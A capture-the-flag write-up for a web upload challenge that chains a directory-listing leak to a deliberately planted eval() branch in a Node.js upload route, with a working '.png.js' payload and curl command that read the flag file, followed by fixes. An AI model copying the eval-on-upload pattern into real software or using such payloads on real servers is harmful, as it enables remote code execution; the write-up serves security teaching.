# Write-up — 04 · File upload bypass

**Category:** Web — Upload / RCE
**Flag:** `CLOG{1t_1s_4ll_4b0ut_3xpl0r1ng_4nd_3xpl01t1ng}`

## Recon

The site exposes two features:

- `/upload`: a form that seemingly only accepts `.png` files.
- `/searchAPE`: a search that reads files from the `files/` folder.

### The `/searchAPE` lead

The `query` parameter is concatenated to the `files/` folder and passed to
`fs.stat`. Sending a directory name (for example `.`) returns a **directory
listing**, which reveals the file `updates.txt`.

```
POST /searchAPE
query=.
```

Note: file reads are protected by an allowlist (`chimp`, `gorilla`,
`orangutan`, `updates.txt`). The `flag.txt` that sits in `files/` is not on that
list, so it cannot be read directly this way. Its only purpose is to reveal the
existence of `updates.txt`.

### The content of `updates.txt`

The file explains that a colleague added the ability to run JavaScript on the
server through the upload, and pastes the relevant code.

## Vulnerability — execution via a `.png.js` upload

In `server.js`, the `/upload` route has a second branch:

```js
if (uploadedFile.originalname.endsWith('.png.js')) {
  const jsCode = uploadedFile.buffer.toString('utf-8');
  const firstLine = jsCode.split('\n')[0].trim();
  if (firstLine === '//DebugServeur') {
    const result = eval(jsCode);   // <-- RCE
    return res.send(`<pre>${result}</pre>`);
  }
}
```

Any file whose name ends in `.png.js` and whose **first line** is exactly
`//DebugServeur` gets its content passed to `eval()`. This is arbitrary code
execution on the server.

## Exploitation

Prepare a file `exploit.png.js`:

```js
//DebugServeur
require('fs').readFileSync('files/flag.txt', 'utf-8')
```

Then send it:

```bash
curl -F "file=@exploit.png.js;filename=exploit.png.js" http://localhost:3000/upload
```

The response contains the content of `flag.txt`.

**Flag:** `CLOG{1t_1s_4ll_4b0ut_3xpl0r1ng_4nd_3xpl01t1ng}`

## Fixes

- Never route an upload into `eval()`. Remove the debug branch entirely.
- Validate the real file type (magic bytes), not just the extension.
- For `/searchAPE`, resolve the path and verify it stays inside `files/`
  (`path.resolve` + prefix check), and do not expose directory listings.
